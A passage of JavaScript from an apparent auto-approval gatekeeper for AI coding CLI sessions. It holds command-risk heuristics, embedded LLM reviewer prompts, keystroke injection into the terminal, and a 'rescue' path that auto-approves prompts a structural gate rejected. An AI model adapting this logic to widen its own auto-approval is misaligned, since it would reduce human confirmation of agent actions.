    ({ clause, clauseRaw } = launcherHeads.next(clause, clauseRaw)); // a leading launcher head is `node …`, before the walker
    // (ruling 7): scope FIRST, all three verdicts
    // decided HERE (never rescued by a later devSafe substring match).
    const w = scopeWalker.next(_stripLeadingControlKeyword(clauseRaw));
    if (SCOPE_RANK[w.worstWriteScope] > SCOPE_RANK[worstScope]) worstScope = w.worstWriteScope; if (w.systemScope) systemScope = true; // floor
    if (w.worstWriteScope === 'protected') {
      protectedWrite = true;
      if (w.transcript) protectedTranscript = true;
      review = { label: 'Protected path write', desc: w.firstProtected ? describeProtectedWrite(w).reason : 'Writes a protected file (transcript, settings, hooks, live DB, shell rc)' };
      continue;
    }
    if (IN_SCOPE_WRITE_HEADS.has(w.head) && w.worstWriteScope === 'in_scope') { firstSafe = (firstSafe && firstSafe.label !== 'Change directory') ? firstSafe : { label: 'In-scope write', desc: 'Writes only inside the project / scratch / agent state dirs' }; continue; }
    // Scope-first only ESCALATES (protected, above); an
    // out_of_scope clause withholds the in-scope-write allow but falls
    // through to devSafe/assignment/control-flow skips (today's routing).
    // Control-flow structure (for/do/done/then/fi/esac/…) executes nothing on its
    // own — skip it so a loop of safe commands is not forced to 'medium' by the
    // loop keywords. The body commands are still classified as their own clauses.
    if (_isControlFlowClause(clause)) { skippedSafe = true; continue; }
    // A shell no-op builtin (`:`, `true`, `false` — bare, no args/redirection)
    // executes nothing on its own; treat it like a control-flow keyword.
    if (_isNoopBuiltinClause(clause)) { skippedSafe = true; continue; }
    // A leading control keyword can be glued onto a real command by the splitter
    // (`do sips …`); strip it so the body command — not the keyword — is judged.
    clause = _stripLeadingControlKeyword(clause);
    clauseRaw = _stripLeadingControlKeyword(clauseRaw);
    if (!clause.trim()) continue;
    // A bare assignment (no command head, no command substitution) just sets a
    // variable — harmless; `VAR=x cmd` is classified by its command, and
    // `VAR=$(cmd)` keeps the inner command, so both fall through below.
    if (/^\w+=/.test(clause) && !w.head && !/\$\((?!\()/.test(clause) && !/`/.test(clause)) { skippedSafe = true; continue; }
    if (_isProcessControlClause(clause)) {
      review = review || { label: 'Process control', desc: 'Terminates processes (kill/pkill) — review the target' };
      continue;
    }
    // A clause's own redirect-target scope is only trustworthy for the
    // heuristicScope OVERRIDE when its head is a verified write-verb (above,
    // already `continue`d) or genuinely read-only (isReadOnlyHead) — an
    // arbitrary interpreter/script (python3, node, npm, …) can write anywhere
    // regardless of what an incidental in-scope shell redirect shows.
    if (!IN_SCOPE_WRITE_HEADS.has(w.head) && !isReadOnlyHead(w.head, { text: clauseRaw })) scopeTrusted = false;
    const safe = classifyDevSafeClause(clause, clauseRaw, w.writes);
    if (safe) { firstSafe = firstSafe || safe; continue; }
    review = review || { label: context.toolName || 'Bash command', desc: 'Routed to AI reviewer/verifier for a decision' };
  }
  const trustedScope = protectedWrite ? 'protected' : (systemScope && SCOPE_RANK[scopeTrusted ? worstScope : 'none'] < SCOPE_RANK.out_of_scope ? 'out_of_scope' : (scopeTrusted ? worstScope : 'none'));
  if (review) return { decision: 'approve', reasoning: 'Compound/unrecognized command — needs review', riskLevel: protectedWrite ? 'high' : 'medium', fallback: !protectedWrite, ruleLabel: review.label, rulePattern: '', ruleDescription: review.desc, heuristicScope: trustedScope, protectedTranscript };
  if (firstSafe) return { decision: 'approve', reasoning: 'Common dev operation (heuristic, all clauses safe)', riskLevel: 'low', ruleLabel: firstSafe.label, rulePattern: firstSafe.re ? firstSafe.re.source : '', ruleDescription: firstSafe.desc, heuristicScope: trustedScope, inScopeWrite: firstSafe.label === 'In-scope write' };
  // Every clause was an inherently-harmless assignment / control-flow keyword /
  // no-op builtin and nothing executed — low risk (e.g.
  // `DEV_CTM_PORT=4856; DEV_MEMDA_PORT=4857`, or a bare `:`).
  if (skippedSafe) {
    return { decision: 'approve', reasoning: 'Variable assignment / control-flow / no-op only (executes nothing)', riskLevel: 'low',
      ruleLabel: 'Variable assignment', rulePattern: '', ruleDescription: 'Sets shell variables / control-flow keywords / no-op builtins only', heuristicScope: trustedScope };
  }

  // Default: medium risk — NOT auto-approved here. Routed to the AI reviewer +
  // verifier; if the AI gate is unavailable it escalates to the user (fail-safe).
  return { decision: 'approve', reasoning: 'Unrecognized command — needs review', riskLevel: 'medium', fallback: true,
    ruleLabel: context.toolName || 'Unknown', rulePattern: '',
    ruleDescription: 'Routed to AI reviewer/verifier for a decision', heuristicScope: trustedScope };
}

// Fail-safe verdict when the AI reviewer cannot produce an answer. We escalate
// (ask the user) rather than fall back to heuristic approval — a missing/erroring
// AI gate must never silently widen auto-approval.
function _aiUnavailableEscalation(detail) {
  return {
    decision: 'escalate',
    riskLevel: 'medium',
    reasoning: `AI reviewer unavailable — escalating for safety${detail ? ` (${detail})` : ''}`,
    ruleLabel: '',
    rulePattern: '',
    ruleDescription: '',
    aiUnavailable: true,
  };
}

// Review the command as a TL/Code Reviewer using the user's configured default
// AI provider (via callBackgroundLlm — Anthropic/OpenAI/Gemini/Ollama/etc.).
// No hardcoded provider or model. `options.callModel` is injectable for tests.
async function reviewWithAI(context, learnedRules, options = {}) {
  const callModel = options.callModel || callBackgroundLlm;
  const rules = Array.isArray(learnedRules) ? learnedRules : [];
  const rulesContext = rules.length > 0
    ? `\nPreviously approved patterns (the user has approved these before):\n${rules.map(r => `- ${r.label}: ${r.description || r.pattern}`).join('\n')}\n`
    : '';

  const system = `You are a senior TL/Code Reviewer acting as a gatekeeper for a developer's AI coding CLI sessions. Decide whether a requested command/tool call is safe to AUTO-APPROVE or should ESCALATE to the developer.

The developer's general approach:
- Approve read-only operations, file reads, searches, and code edits within their project
- Approve git read/commit operations and running their own dev scripts
- Approve npm/pip install for known dependencies and local dev-server restarts
- Be cautious about: force push, deleting production/shared data, modifying CI/CD, running unknown binaries, writing to system directories, destructive DB ops, exfiltrating data

Be pragmatic for a local dev environment, but ESCALATE anything that could cause irreversible damage or affect production/shared systems. Return ONLY valid JSON (no markdown fences).`;

  const prompt = `${rulesContext}
Current request being reviewed:
Tool: ${context.toolName}
Command/Content:
${(context.command || '').slice(0, 1500)}

Safety Warning: ${context.warning || 'None'}

Return ONLY this JSON shape:
{
  "decision": "approve" | "escalate",
  "riskLevel": "low" | "medium" | "high",
  "reasoning": "brief explanation (1-2 sentences)",
  "ruleLabel": "short label for this type of operation",
  "rulePattern": "regex pattern that would match similar future requests",
  "ruleDescription": "human-readable description of what this rule covers"
}`;

  let response;
  try {
    response = await callModel(prompt, { system, maxTokens: 512, temperature: 0.1, task: 'approval-review' });
  } catch (e) {
    console.error('[approval-agent] AI reviewer call failed:', e.message);
    return _aiUnavailableEscalation(e.reason || e.message);
  }

  const text = (response && (response.text ?? response)) || '';
  const result = _extractJsonObject(typeof text === 'string' ? text : '');
  if (!result) {
    console.error('[approval-agent] Could not parse AI reviewer response — escalating for safety');
    return _aiUnavailableEscalation('unparseable response');
  }

  return {
    decision: result.decision === 'approve' ? 'approve' : 'escalate',
    riskLevel: result.riskLevel || 'medium',
    reasoning: result.reasoning || '',
    ruleLabel: result.ruleLabel || '',
    rulePattern: result.rulePattern || '',
    ruleDescription: result.ruleDescription || '',
  };
}

// Duration (ms) to suppress WS output after sending an approval keystroke.
// During this window the TUI redraws (erases options, shows spinner) — streaming
// the intermediate ANSI frames to the client causes brief visual garble.
// The headless terminal still receives all data; after the window expires,
// server.js sends a clean snapshot to the client.
const APPROVAL_TRANSITION_MS = 300;
const APPROVAL_TRANSITION_SETTLE_MS = 150;

// Provider transition verification window. It is observational only: all
// writable bytes are already part of the provider-owned one-shot mapping.
const VERIFY_WINDOW_MS = 500;

// Approval rescue is intentionally bounded. It is not a replacement for the
// provider parser/gate; it tries one missed prompt, verifies the outcome, and
// suppresses repeated failures by exact fingerprint.
const RESCUE_RETRY_COOLDOWN_MS = 10 * 60 * 1000;
const RESCUE_FAILURE_COOLDOWN_MS = 60 * 60 * 1000;
const RESCUE_WARN_COOLDOWN_MS = 30 * 60 * 1000;
const RESCUE_MAX_CONSECUTIVE_FAILURES = 2;
const RESCUE_ARTIFACT_FINGERPRINT_VERSION = 'provider-artifact-v1';

// The only PTY-writing approval primitive. It consumes an unexpired provider
// lease and writes the adapter-declared byte sequence exactly once. It never
// invents Enter, backspace, or a repair write after lease consumption.
// pre-write refusal is retryable and must never open the breaker.
function _refused(reasonCode) {
  return { sent: false, refusedBeforeWrite: true, reasonCode };
}

async function sendApprovalKeystroke(session, context, headlessWorker, options = {}) {
  // User-input priority: if the human is actively interacting with this session's prompt,
  // yield — do not inject. This is checked at fire-time (covers both immediate and the
  // setTimeout-deferred guarded path) so a keystroke the user just started navigating is
  // left alone. Steady-state auto-approval (no recent manual input) is unaffected.
  if (session && _userIsDriving(session.id)) {
    const sid = session.id ? session.id.slice(0, 8) : '?';
    console.log(`[approval-agent] Skipping injection for session ${sid} — user is actively driving (backoff ${USER_BACKOFF_MS}ms)`);
    return _refused('lease_or_writer_rejected');
  }
  const interaction = options.interaction;
  const lease = options.lease;
  const sessionId = String(options.sessionId || session?.id || '');
  if (!interaction || !lease) {
    const sid = session?.id ? session.id.slice(0, 8) : '?';
    console.warn(`[approval-agent] Skipping injection for session ${sid} — no provider-issued write lease`);
    return _refused('lease_or_writer_rejected');
  }
  const source = String(options.source || 'fast_path');
  if (source !== 'human_pending'
      && !_settingBoolean('approval_shadow_execution_enabled', true)) return _refused('lease_or_writer_rejected');
  if (source === 'rescue_scan'
      && !_settingBoolean('approval_rescue_execution_enabled', true)) return _refused('lease_or_writer_rejected');
  const optionIndex = Number.isInteger(options.optionIndex) ? options.optionIndex : lease.optionIndex;
  const option = interaction.approval?.options?.[optionIndex];
  if (!option) return _refused('lease_or_writer_rejected');
  const sid = sessionId ? sessionId.slice(0, 8) : '?';
  const decidedBy = context._decidedBy || 'unknown';
  const ruleLabel = context._ruleLabel || context.toolName || 'Unknown';
  const execution = await executeApprovalWrite({
    lease,
    sessionId,
    interaction,
    optionIndex,
    humanInputGeneration: Number(options.humanInputGeneration || 0),
    nowMs: approvalNow(), // the scheduler's clock issued the lease; validate it on the same one
    preWriteValidate: options.preWriteValidate,
    write: (data) => {
      // Admission consumes the opaque lease before this callback. Keep every
      // browser-visible transition side effect behind that same boundary so a
      // copied, stale, or tampered lease is completely inert.
      const transitionMs = headlessWorker && session.id
        ? Math.max(APPROVAL_TRANSITION_MS, VERIFY_WINDOW_MS + APPROVAL_TRANSITION_SETTLE_MS)
        : APPROVAL_TRANSITION_MS;
      session._approvalTransitionUntil = Date.now() + transitionMs;

      // Let the worker observe a verification window. It cannot authorize or
      // repair terminal input.
      if (headlessWorker && session.id) {
        try {
          headlessWorker.postMessage({
            type: 'verify-start',
            sessionId: session.id,
            windowMs: VERIFY_WINDOW_MS,
          });
        } catch {}
      }

      console.log(`[approval-agent] Sending provider-owned approval bytes for session ${sid} decidedBy=${decidedBy} label="${ruleLabel}"`);
      // route through the SAME lifecycle funnel every other write uses --
      // NEVER a direct session.ptyProcess.write (bin/pty-input-path-lint.js enforces this
      // textually across this file). `sent` here still only means "posted"; a failed ack
      // is diagnosed the same way as any other write (_onHostInputAck). Production always
      // wires this via setLifecyclePtyWriter at server.js module load, same pattern as
      // setApprovalRunOp/setApprovalAdmissionRecorder above.
      if (_lifecyclePtyWriter) _lifecyclePtyWriter(session, data, 'approval');
      else console.warn(`[approval-agent] no lifecycle PTY writer wired for session ${sid} -- byte dropped`);
    },
    approvalWriteMutexToken: options.approvalWriteMutexToken,
  });
  if (execution.status !== 'executed') {
    console.warn(`[approval-agent] Skipping injection for session ${sid} — lease rejected (${execution.reasonCode || 'unknown'})`);
    // writer_failed means write() was invoked (and threw) — not a
    // pre-write refusal; every other rejection happens before the callback runs.
    if (execution.reasonCode === 'writer_failed') {
      return { sent: false, refusedBeforeWrite: false, reasonCode: 'writer_callback_failed' };
    }
    return _refused('lease_or_writer_rejected');
  }

  return { sent: true, refusedBeforeWrite: false, reasonCode: 'provider_input_executed' };
}

function _hashRescue(value) {
  return crypto.createHash('sha256').update(String(value || '')).digest('hex').slice(0, 32);
}

function approvalRescueFingerprint(context, providerId, rawText, gateReason) {
  const normalizedProvider = providerId || context?.providerId || 'unknown';
  const signature = context
    ? normalizeCommandSignature(context.toolName, context.command)
    : '';
  const body = signature || String(rawText || '').replace(/\s+/g, ' ').trim().slice(-1000);
  return _hashRescue(`${normalizedProvider}\n${gateReason || ''}\n${context?.toolName || ''}\n${body}`);
}

function _getRescuePattern(fingerprint) {
  try { return dbModule.getApprovalRescuePattern?.(fingerprint) || null; } catch { return null; }
}

function _saveRescuePattern(row) {
  try { return dbModule.saveApprovalRescuePattern?.(row) || row; } catch (e) {
    console.error('[approval-rescue] DB error:', e.message);
    return row;
  }
}

function _baseRescueRow(fingerprint, existing, meta = {}) {
  const now = Date.now();
  return {
    fingerprint,
    providerId: meta.providerId || existing?.provider_id || '',
    detectionSource: meta.source || existing?.detection_source || '',
    gateReason: meta.gateReason || existing?.gate_reason || '',
    status: existing?.status || 'candidate',
    attempts: Number(existing?.attempts || 0),
    successes: Number(existing?.successes || 0),
    failures: Number(existing?.failures || 0),
    consecutiveFailures: Number(existing?.consecutive_failures || 0),
    lastDecision: existing?.last_decision || '',
    lastOutcome: existing?.last_outcome || '',
    lastDiagnosis: existing?.last_diagnosis || '',
    ruleLabel: existing?.rule_label || '',
    ruleDescription: existing?.rule_description || '',
    promotedRuleId: existing?.promoted_rule_id || null,
    cooldownUntilMs: Number(existing?.cooldown_until_ms || 0),
    lastWarningAtMs: Number(existing?.last_warning_at_ms || 0),
    lastSeenAtMs: now,
    lastAttemptAtMs: Number(existing?.last_attempt_at_ms || 0),
  };
}

function _extractJsonObject(text) {
  const raw = String(text || '').trim();
  const match = raw.match(/\{[\s\S]*\}/);
  if (!match) return null;
  try { return JSON.parse(match[0]); } catch { return null; }
}

async function reviewApprovalRescueCandidate(context, meta = {}, options = {}) {
  const heuristic = reviewWithHeuristics(context);
  // Match the hook path — store heuristicScope before any later decidePause.
  context.heuristicScope = heuristic.heuristicScope || 'none';
  if (heuristic.policyFinal && heuristic.decision === 'approve' && heuristic.riskLevel === 'low') {
    return {
      safeToTry: true,
      decidedBy: 'heuristic-rescue',
      missType: 'structural_gate_miss',
      reasoning: heuristic.reasoning,
      ruleLabel: heuristic.ruleLabel || context.toolName || 'Approval',
      ruleDescription: heuristic.ruleDescription || '',
      fallbackHeuristic: true,
    };
  }
  if (heuristic.riskLevel === 'high' || heuristic.decision === 'escalate') {
    return {
      safeToTry: false,
      decidedBy: 'heuristic-rescue',
      missType: 'blocked_by_policy',
      shouldWarnUser: true,
      reasoning: heuristic.reasoning || 'High-risk operation detected.',
      ruleLabel: heuristic.ruleLabel || context.toolName || 'Approval',
      ruleDescription: heuristic.ruleDescription || '',
      fallbackHeuristic: true,
    };
  }

  const callModel = options.callModel || callBackgroundLlm;
  if (options.disableAi !== true && typeof callModel === 'function') {
    const prompt = `You are CTM's approval-rescue monitor.

The deterministic approval pipeline saw approval-shaped terminal text but rejected it before policy could act.

Decide whether this is an ACTIVE approval prompt that should be auto-approved exactly once.

Rules:
- Only approve if the prompt is active, current, and the operation is safe for a local coding session.
- Never choose a durable allow-all option during rescue.
- If the provider parser already detected the prompt but a structural gate rejected it, this is not a new provider pattern.
- If the deterministic path missed this because an unknown/new provider has a new prompt shape, set missType to "new_provider_pattern".
- If it looks like an existing provider parser/gate/race bug, set missType to "structural_gate_miss", "parser_bug", or "race".
- If stale or uncertain, safeToTry must be false.

Provider: ${meta.providerId || context.providerId || 'unknown'}
Gate reason: ${meta.gateReason || 'unknown'}
Source: ${meta.source || 'unknown'}
Provider parser detected prompt: ${meta.rawDetected ? 'yes' : 'no'}
Generic hint detected prompt: ${meta.hintDetected ? 'yes' : 'no'}
Tool: ${context.toolName}
Command:
${String(context.command || '').slice(0, 1500)}

Warning: ${context.warning || 'none'}
Detected context:
${String(context.fullContext || '').slice(0, 2000)}

Heuristic policy says: ${heuristic.decision || 'unknown'} / ${heuristic.riskLevel || 'unknown'} / ${heuristic.reasoning || ''}

Return only JSON:
{
  "safeToTry": true or false,
  "missType": "new_provider_pattern" or "structural_gate_miss" or "parser_bug" or "race" or "stale_screen" or "blocked_by_policy" or "unknown",
  "reasoning": "one sentence",
  "ruleLabel": "short label",
  "ruleDescription": "short description",
  "shouldWarnUser": true or false
}`;

    try {
      const response = await callModel(prompt, {
        task: 'approval-rescue',
        modelTier: 'fast',
        maxTokens: 512,
        temperature: 0,
        thinking: 'disabled',
        reasoningEffort: 'low',
        timeoutMs: Number(options.modelTimeoutMs || 45000),
      });
      const parsed = _extractJsonObject(response?.text || response);
      if (parsed) {
        return {
          safeToTry: !!parsed.safeToTry,
          decidedBy: 'ai-rescue',
          missType: String(parsed.missType || 'unknown'),
          reasoning: String(parsed.reasoning || ''),
          ruleLabel: String(parsed.ruleLabel || context.toolName || 'Approval'),
          ruleDescription: String(parsed.ruleDescription || ''),
          shouldWarnUser: !!parsed.shouldWarnUser,
          model: response?.model || '',
        };
      }
    } catch (e) {
      if (options.logModelErrors !== false) {
        console.warn('[approval-rescue] AI review unavailable, falling back to deterministic low-risk policy:', e.message);
      }
    }
  }

  const explicitLowRisk = heuristic.decision === 'approve'
    && heuristic.riskLevel === 'low'
    && !heuristic.fallback;
  return {
    safeToTry: explicitLowRisk,
    decidedBy: 'heuristic-rescue',
    missType: explicitLowRisk ? 'structural_gate_miss' : 'unknown',
    reasoning: explicitLowRisk
      ? heuristic.reasoning
      : 'No confident AI or deterministic low-risk approval decision was available.',
    ruleLabel: heuristic.ruleLabel || context.toolName || 'Approval',
    ruleDescription: heuristic.ruleDescription || '',
    shouldWarnUser: !explicitLowRisk,
    fallbackHeuristic: true,
  };
}

function _diagnoseApprovalRescueMissType(review, context, meta = {}) {
  const pid = meta.providerId || context?.providerId || '';
  const knownProvider = !!(pid && getProvider(pid));
  const missType = String(review?.missType || 'unknown');
  const gateReason = String(meta.gateReason || meta.reason || '');
  const source = String(meta.source || '');
  const providerAlreadySawPrompt = !!meta.rawDetected || !!gateReason || /gate-miss/i.test(source);

  // AI decides whether a one-shot rescue is safe. Promotion is architecture,
  // not vibes: if a known provider already detected the approval and only the
  // structural gate rejected it, the root cause is our parser/gate path.
  if (missType === 'new_provider_pattern' && knownProvider && providerAlreadySawPrompt) {
    return 'structural_gate_miss';
  }
  return missType;
}

function _shouldPromoteApprovalRescuePattern(review, context, meta = {}) {
  const diagnosis = _diagnoseApprovalRescueMissType(review, context, meta);
  if (diagnosis !== 'new_provider_pattern') return false;
  const pid = meta.providerId || context?.providerId || '';
  const knownProvider = !!(pid && getProvider(pid));
  return !knownProvider;
}
// @a4-epilogue-begin
srv.$provide({
  get classifyBlockReason() { return classifyBlockReason; },
  get VERIFIER_OVERALL_TIMEOUT_MS() { return VERIFIER_OVERALL_TIMEOUT_MS; },
  get _withTimeout() { return _withTimeout; },
  get _highRiskNeedsHumanWhenUnverified() { return _highRiskNeedsHumanWhenUnverified; },
  get _approvalPosture() { return _approvalPosture; },
  get _postureSkipsMediumVerifier() { return _postureSkipsMediumVerifier; },
  get _postureHoldsMedium() { return _postureHoldsMedium; },
  get _verifyAutoApprovalOrBlock() { return _verifyAutoApprovalOrBlock; },
  get _splitShellClauses() { return _splitShellClauses; },
  get _isProcessControlClause() { return _isProcessControlClause; },
  get _isTmpScopedRmClause() { return _isTmpScopedRmClause; },
  get _isPortScopedKillClause() { return _isPortScopedKillClause; },
  get _isDevCleanupCommand() { return _isDevCleanupCommand; },
  get _mcpAnnoRaw() { return _mcpAnnoRaw; }, set _mcpAnnoRaw(v) { _mcpAnnoRaw = v; },
  get _mcpAnnoAt() { return _mcpAnnoAt; }, set _mcpAnnoAt(v) { _mcpAnnoAt = v; },
  get _mcpAnnoSeeded() { return _mcpAnnoSeeded; }, set _mcpAnnoSeeded(v) { _mcpAnnoSeeded = v; },
  get _refreshMcpAnnotations() { return _refreshMcpAnnotations; },
  get reviewWithHeuristics() { return reviewWithHeuristics; }, get reviewWithAI() { return reviewWithAI; },
  get VERIFY_WINDOW_MS() { return VERIFY_WINDOW_MS; },
  get RESCUE_RETRY_COOLDOWN_MS() { return RESCUE_RETRY_COOLDOWN_MS; },
  get RESCUE_FAILURE_COOLDOWN_MS() { return RESCUE_FAILURE_COOLDOWN_MS; },
  get RESCUE_WARN_COOLDOWN_MS() { return RESCUE_WARN_COOLDOWN_MS; },
  get RESCUE_MAX_CONSECUTIVE_FAILURES() { return RESCUE_MAX_CONSECUTIVE_FAILURES; },
  get RESCUE_ARTIFACT_FINGERPRINT_VERSION() { return RESCUE_ARTIFACT_FINGERPRINT_VERSION; },
  get sendApprovalKeystroke() { return sendApprovalKeystroke; },
  get approvalRescueFingerprint() { return approvalRescueFingerprint; },
  get _getRescuePattern() { return _getRescuePattern; },
  get _saveRescuePattern() { return _saveRescuePattern; }, get _baseRescueRow() { return _baseRescueRow; },
  get reviewApprovalRescueCandidate() { return reviewApprovalRescueCandidate; },
  get _diagnoseApprovalRescueMissType() { return _diagnoseApprovalRescueMissType; },
  get _shouldPromoteApprovalRescuePattern() { return _shouldPromoteApprovalRescuePattern; },
}, 'fcffffffffffflllfffccccccffffffff');
}; // @a4-epilogue-end
